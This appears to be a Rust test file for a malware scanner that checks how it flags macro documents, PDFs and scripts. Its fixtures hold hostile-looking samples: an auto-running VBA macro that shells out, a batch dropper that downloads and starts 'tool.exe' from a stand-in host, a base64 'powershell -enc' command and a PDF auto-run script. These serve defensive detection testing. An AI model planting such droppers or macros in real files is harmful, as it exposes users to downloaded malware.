#[allow(dead_code)]
#[path = "../../documents/tests/documents/fixtures/compound.rs"]
mod compound;
#[allow(dead_code)]
#[path = "../../documents/tests/documents/fixtures/package.rs"]
mod package;
#[allow(dead_code)]
#[path = "../../documents/tests/documents/fixtures/pdf.rs"]
mod pdf;
mod support;
#[allow(dead_code)]
#[path = "../../documents/tests/documents/fixtures/vba.rs"]
mod vba;

use compound::{compound, packager_object};
use package::Package;
use pdf::Pdf;
use report::{
    BehaviourId, Format, Gap, Indicator, IndicatorKind, Proof, Report, SignalId, StageState,
};
use support::{has_behaviour, has_signal, pack, rule_file, scan, scan_with};
use vba::{module, project};

const ADDRESS: &str = "https://downloads.one-host.ru/tool.bin";
const MEGABYTE: usize = 1024 * 1024;

fn joined(pieces: &[&str]) -> String {
    pieces.concat()
}

fn macro_text() -> String {
    joined(&[
        "Attribute VB_Name = \"ThisDocument\"\r\nSub AutoOp",
        "en()\r\n  note = \"",
        ADDRESS,
        "\"\r\n  Sh",
        "ell \"ca",
        "lc.exe\"\r\nEnd Sub\r\n",
    ])
}

fn macro_document() -> Vec<u8> {
    Package::macro_word("")
        .part(
            "word/vbaProject.bin",
            "application/vnd.ms-office.vbaProject",
            project(&[module("ThisDocument", macro_text())]),
        )
        .build()
}

fn opening_pdf() -> Vec<u8> {
    let script = joined(&["app.al", "ert('a note for the reader');"]);
    Pdf::with_catalog("/OpenAction 4 0 R")
        .page("")
        .object(4, "<</S/JavaScript/JS 5 0 R>>")
        .packed_stream(5, "", script.as_bytes())
        .build()
}

fn every_claim_has_evidence(report: &Report) {
    let claims = report
        .signals
        .iter()
        .map(|signal| &signal.evidence)
        .chain(report.behaviours.iter().map(|b| &b.evidence));
    for evidence in claims {
        assert!(!evidence.is_empty());
        for id in evidence {
            assert!(report.evidence.iter().any(|proof| &proof.id == id), "{id}");
        }
    }
}

fn indicator<'r>(report: &'r Report, value: &str) -> Option<&'r Indicator> {
    report.indicators.iter().find(|found| found.value == value)
}

#[test]
fn a_macro_reaches_every_stage() {
    let rules = pack(
        &[rule_file(
            "s",
            r#"rule Macro_Text { strings: $a = "one-host.ru" condition: $a }"#,
        )],
        &[("s/Macro_Text", "suspicious")],
    );
    let report = scan_with("letter.docm", &macro_document(), Some(&rules));

    assert_eq!(report.file.format, Format::Ooxml);
    assert_eq!(report.gaps, []);
    assert_eq!(report.stages.structure, StageState::Done);
    assert!(has_signal(&report, SignalId::MacroAutorun));
    assert!(has_signal(&report, SignalId::RuleSuspicious));
    assert!(has_behaviour(&report, BehaviourId::RunsMacro));
    assert!(has_behaviour(&report, BehaviourId::RunsCommands));
    every_claim_has_evidence(&report);

    let office = report.office.as_ref().expect("office details");
    assert_eq!(office.macros[0].name, "ThisDocument");
    let source = &report.parts[0];
    assert_eq!(source.name, "word/vbaProject.bin, macro source");
    assert_eq!(source.sha256.len(), 64);
    assert_eq!(report.rules[0].part.as_ref(), Some(&source.name));

    let string = report
        .strings
        .kept
        .iter()
        .find(|string| string.text.contains(ADDRESS))
        .expect("a string of the macro");
    assert_eq!(string.origin.as_ref(), Some(&source.name));
    let address = indicator(&report, ADDRESS).expect("an address of the macro");
    assert_eq!(address.kind, IndicatorKind::Url);
    assert_eq!(address.origin.as_ref(), Some(&source.name));
}

#[test]
fn a_remote_template_is_a_signal_and_an_indicator() {
    let file = Package::word("")
        .external("word/_rels/settings.xml.rels", "attachedTemplate", ADDRESS)
        .build();
    let report = scan("letter.docx", &file);
    assert!(has_signal(&report, SignalId::RemoteContent));
    assert!(has_behaviour(&report, BehaviourId::LoadsRemoteTemplate));
    every_claim_has_evidence(&report);
    let address = indicator(&report, ADDRESS).expect("the template's address");
    assert_eq!(
        address.origin.as_deref(),
        Some("word/_rels/settings.xml.rels")
    );
}

#[test]
fn an_embedded_file_is_told_by_its_name_and_content() {
    let script = b"var total = 1;\nfunction add(a) { return a + total; }\n";
    let object = compound(&[("/\u{1}Ole10Native", &packager_object("notes.js", script))]);
    let file = Package::word("")
        .file("word/embeddings/oleObject1.bin", object)
        .build();
    let report = scan("letter.docx", &file);
    let embedded = &report.office.as_ref().expect("office details").embedded[0];
    assert_eq!(
        (embedded.name.as_str(), embedded.format),
        ("notes.js", Format::Javascript)
    );
    let part = report
        .parts
        .iter()
        .find(|part| part.name.ends_with("notes.js"))
        .expect("the embedded file as a part");
    assert_eq!(part.format, Format::Javascript);
    assert_eq!(part.size, script.len() as u64);
}

#[test]
fn a_dropper_script_inside_a_document_is_a_warning_sign() {
    let script = joined(&[
        "@echo off\r\ncu",
        "rl -o tool.exe https://downloads.one-host.ru/tool.exe\r\nst",
        "art tool.exe\r\n",
    ]);
    let object = compound(&[(
        "/\u{1}Ole10Native",
        &packager_object("run.bat", script.as_bytes()),
    )]);
    let document = |content: Vec<u8>| {
        Package::word("")
            .file("word/embeddings/oleObject1.bin", content)
            .build()
    };
    let report = scan("letter.docx", &document(object));
    assert!(has_signal(&report, SignalId::ScriptDropper));
    every_claim_has_evidence(&report);
    let is_placed = report.evidence.iter().any(|evidence| {
        matches!(&evidence.proof, Proof::Code { origin: Some(origin), .. } if origin.contains("run.bat"))
    });
    assert!(is_placed, "{:?}", report.evidence);

    let harmless = packager_object("run.bat", b"@echo off\r\necho Hello\r\npause\r\n");
    let report = scan(
        "letter.docx",
        &document(compound(&[("/\u{1}Ole10Native", &harmless)])),
    );
    assert!(!has_signal(&report, SignalId::ScriptDropper));
}

#[test]
fn more_embedded_files_than_can_be_matched_leave_a_gap() {
    let rules = pack(
        &[rule_file(
            "s",
            "rule Marked { strings: $a = \"marker\" condition: $a }",
        )],
        &[("s/Marked", "suspicious")],
    );
    let gaps = |count: usize| {
        let file = (0..count).fold(Package::word(""), |file, index| {
            file.file(
                &format!("word/embeddings/{index}.bin"),
                format!("note number {index}").into_bytes(),
            )
        });
        scan_with("letter.docx", &file.build(), Some(&rules)).gaps
    };
    assert_eq!(gaps(40), []);
    assert_eq!(gaps(400), [Gap::UnpackingStopped]);
}

#[test]
fn a_script_that_cannot_be_read_in_full_leaves_a_gap() {
    let script = joined(&[
        "$items = Get-ChildItem | Where-Object { $_.Length -gt 10 }\n",
        &"(".repeat(400),
        "i",
        "ex $items",
        &")".repeat(400),
    ]);
    let report = scan("counting.ps1", script.as_bytes());
    assert_eq!(report.gaps, [Gap::UnpackingStopped]);
}

#[test]
fn a_script_inside_a_compressed_pdf_stream_reaches_the_rules() {
    let rules = pack(
        &[rule_file(
            "s",
            r#"rule Pdf_Script { strings: $a = "a note for the reader" condition: $a }"#,
        )],
        &[("s/Pdf_Script", "ungraded")],
    );
    let report = scan_with("invoice.pdf", &opening_pdf(), Some(&rules));
    assert_eq!(report.file.format, Format::Pdf);
    assert_eq!(report.gaps, []);
    assert!(has_signal(&report, SignalId::PdfActive));
    assert!(has_behaviour(&report, BehaviourId::RunsPdfScript));
    every_claim_has_evidence(&report);
    assert_eq!(report.rules[0].part.as_deref(), Some("PDF JavaScript"));
    assert_eq!(report.pdf.expect("pdf details").scripts.len(), 1);
}

#[test]
fn an_encoded_command_reaches_the_rules_as_a_layer() {
    let rules = pack(
        &[rule_file(
            "s",
            r#"rule Layer_Text { strings: $a = "the inner message" condition: $a }"#,
        )],
        &[("s/Layer_Text", "ungraded")],
    );
    let command = "SQBuAHYAbwBrAGUALQBFAHgAcAByAGUAcwBzAGkAbwBuACAAJwBXAHIAaQB0AGUALQBIAG8AcwB0ACAAIgB0AGgAZQAgAGkAbgBuAGUAcgAgAG0AZQBzAHMAYQBnAGUAIgAnAA==";
    let script = joined(&["@echo off\r\npower", "shell -e", "nc ", command, "\r\n"]);
    let report = scan_with("start.cmd", script.as_bytes(), Some(&rules));
    assert_eq!(report.file.format, Format::Batch);
    assert_eq!(report.gaps, []);
    assert!(has_signal(&report, SignalId::ScriptDropper));
    assert!(has_behaviour(&report, BehaviourId::HidesCode));
    every_claim_has_evidence(&report);
    let layer = &report.parts[0];
    assert_eq!(report.rules[0].part.as_ref(), Some(&layer.name));
    assert!(report.evidence.iter().any(|evidence| matches!(
        &evidence.proof,
        Proof::Code { origin: Some(origin), .. } if origin == &layer.name
    )));
    assert_eq!(report.script.expect("script details").layers.len(), 1);
    assert!(report.strings.kept.iter().any(|string| {
        string.origin.as_ref() == Some(&layer.name) && string.text.contains("the inner message")
    }));
}

#[test]
fn scripts_are_recognised_in_any_encoding() {
    let text = "param([string]$Name)\nWrite-Host \"Hello $Name\"\n";
    let wide: Vec<u8> = text.encode_utf16().flat_map(u16::to_le_bytes).collect();
    for bytes in [text.as_bytes().to_vec(), wide] {
        let report = scan("hello.ps1", &bytes);
        assert_eq!(report.file.format, Format::Powershell);
        assert_eq!(report.stages.structure, StageState::Done);
        assert_eq!(report.gaps, []);
        assert!(report.signals.is_empty(), "{:?}", report.signals);
    }
}

#[test]
fn what_cannot_be_read_in_full_is_named() {
    let object = packager_object("notes.exe", b"MZ harmless content");
    let digits: String = object.iter().map(|byte| format!("{byte:02x}")).collect();
    let rich_text = format!("{{\\rtf1{{\\object{{\\*\\objdata {digits}}}}}}}");
    let rich_text = scan("letter.rtf", rich_text.as_bytes());
    assert_eq!(rich_text.file.format, Format::Rtf);
    assert_eq!(rich_text.gaps, [Gap::Unsupported]);
    assert!(!rich_text.parts.is_empty());

    let locked = compound(&[
        ("/EncryptionInfo", &[4, 0, 4, 0]),
        ("/EncryptedPackage", &[0x5a; 512]),
    ]);
    assert_eq!(scan("letter.docx", &locked).gaps, [Gap::Encrypted]);

    let bomb = Package::word("")
        .file("word/embeddings/object.bin", vec![b'a'; 65 * MEGABYTE])
        .build();
    let bomb = scan("letter.docx", &bomb);
    assert_eq!(bomb.gaps, [Gap::UnpackingStopped]);
}

#[test]
fn rules_still_see_a_document_that_was_cut_off() {
    let rules = pack(
        &[rule_file(
            "s",
            r#"rule Raw { strings: $a = "PK\x03\x04" $b = "%PDF-" condition: any of them }"#,
        )],
        &[("s/Raw", "ungraded")],
    );
    for (name, whole) in [("letter.docm", macro_document()), ("a.pdf", opening_pdf())] {
        for share in 1..8 {
            let cut = &whole[..whole.len() * share / 8];
            let report = scan_with(name, cut, Some(&rules));
            assert!(!report.gaps.is_empty(), "{name} cut to {share}/8");
            assert_eq!(report.stages.rules, StageState::Done);
            assert!(report.rules.iter().any(|found| found.part.is_none()));
            every_claim_has_evidence(&report);
        }
    }
}
